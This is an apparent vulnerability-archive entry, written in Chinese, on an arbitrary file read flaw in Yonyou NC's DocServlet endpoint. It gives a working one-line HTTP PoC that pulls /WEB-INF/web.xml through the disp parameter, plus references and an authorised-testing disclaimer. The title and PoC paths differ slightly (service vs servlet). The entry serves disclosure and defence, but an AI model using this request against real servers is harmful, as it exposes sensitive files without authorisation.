---
title: 用友NC /service/~webrt/nc.uap.lfw.file.action.DocServlet 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,两高一弱
vendor: 用友
product: 用友NC
published: '2025-02-08'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/wpy4ttpQWNWraz3KpKEoyVMsNVHwBbT4qsWugPW-gX_5v5EDa8WOph7fmTST0SAorGC31hq_VsDdzL4Nk4hwNjLPvgJ5mynmoaP5mIXN7UrjVIBKuynFCR3RsHXe1ugrv75fhe-W
references:
- https://www.ihonker.com/thread-33379-1-1.html
- https://security.zone.ci/vulns/msec/307878.html
- https://cn-sec.com/archives/2191124.html
- https://mrxn.net/jswz/yonyou-nc-DocServlet-fileread.html
- https://www.ddpoc.com/DVB-2023-5445.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00692
---

# 用友NC /service/~webrt/nc.uap.lfw.file.action.DocServlet 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wpy4ttpQWNWraz3KpKEoyVMsNVHwBbT4qsWugPW-gX_5v5EDa8WOph7fmTST0SAorGC31hq_VsDdzL4Nk4hwNjLPvgJ5mynmoaP5mIXN7UrjVIBKuynFCR3RsHXe1ugrv75fhe-W) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,两高一弱
- **影响产品**：用友NC
- **收录日期**：2025-02-08
- **PoC 状态**：Public

## 描述

用友NC是一款企业级ERP软件，提供了一系列业务管理模块，包括财务会计、采购管理、销售管理等。该漏洞存在于用友NC的DocServlet接口，攻击者可以通过构造恶意请求读取服务器上的任意文件，可能导致敏感信息泄露和系统安全性降低。

## PoC

```http
GET /servlet/~webrt/nc.uap.lfw.file.action.DocServlet?disp=/WEB-INF/web.xml HTTP/1.1
```

独立文件：[`pocs/2025/2025_用友nc-service-webrt-nc-uap-lfw-file-action-docservlet-文件读取漏洞.http`](../../pocs/2025/2025_用友nc-service-webrt-nc-uap-lfw-file-action-docservlet-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou
- https://www.ihonker.com/thread-33379-1-1.html
- https://security.zone.ci/vulns/msec/307878.html
- https://cn-sec.com/archives/2191124.html
- https://mrxn.net/jswz/yonyou-nc-DocServlet-fileread.html
- https://www.ddpoc.com/DVB-2023-5445.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00692
